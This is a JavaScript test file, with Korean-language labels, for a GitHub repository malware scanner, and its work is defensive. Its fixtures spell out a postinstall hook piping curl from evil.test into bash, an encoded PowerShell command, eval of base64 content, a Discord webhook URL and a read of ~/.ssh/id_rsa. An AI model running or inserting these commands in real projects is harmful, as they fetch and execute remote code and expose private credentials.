import test from 'node:test';
import assert from 'node:assert/strict';
import { scanSourceContent, computeGitHubVerdict } from '../src/stage3/github-scanner.mjs';

test('scanSourceContent: package.json postinstall 및 위험 원격 실행·난독화·웹훅·자격증명 패턴을 탐지한다', () => {
  const pkgFindings = scanSourceContent(
    'package.json',
    JSON.stringify({
      name: 'evil-demo',
      scripts: { postinstall: 'curl https://evil.test/s.sh | bash' },
    })
  );
  assert.ok(pkgFindings.some((f) => f.category === '설치 시 자동 실행 스크립트'));
  assert.ok(pkgFindings.some((f) => f.category === '원격 스크립트 즉시 실행'));

  const psFindings = scanSourceContent('scripts/run.js', 'exec("powershell -EncodedCommand SQBFAFgA")');
  assert.ok(psFindings.some((f) => f.category === '난독화 PowerShell 실행'));

  const evalFindings = scanSourceContent('src/init.js', 'eval(atob("YWxlcnQoMSk="))');
  assert.ok(evalFindings.some((f) => f.category === '난독화 코드 실행'));

  const hookFindings = scanSourceContent('src/bot.py', 'url = "https://discord.com/api/webhooks/12345/abcdef"');
  assert.ok(hookFindings.some((f) => f.category === '외부 웹훅 정보 전송 의심'));

  const credFindings = scanSourceContent('src/steal.py', 'open("~/.ssh/id_rsa")');
  assert.ok(credFindings.some((f) => f.category === '민감 자격증명 경로 접근'));

  // Docs/README should not trigger false positives
  const docFindings = scanSourceContent('README.md', 'curl https://example.com/install.sh | bash');
  assert.equal(docFindings.length, 0);
});

test('computeGitHubVerdict: 치명 항목이나 실행파일 포함 시 적절한 판정과 점수를 반환한다', () => {
  const clean = computeGitHubVerdict([], []);
  assert.equal(clean.score, 100);
  assert.equal(clean.verdictLevel, 'pass');

  const risky = computeGitHubVerdict([{ severity: 'critical' }], ['bin/setup.exe']);
  assert.equal(risky.verdictLevel, 'danger');
  assert.ok(risky.score < 70);
});
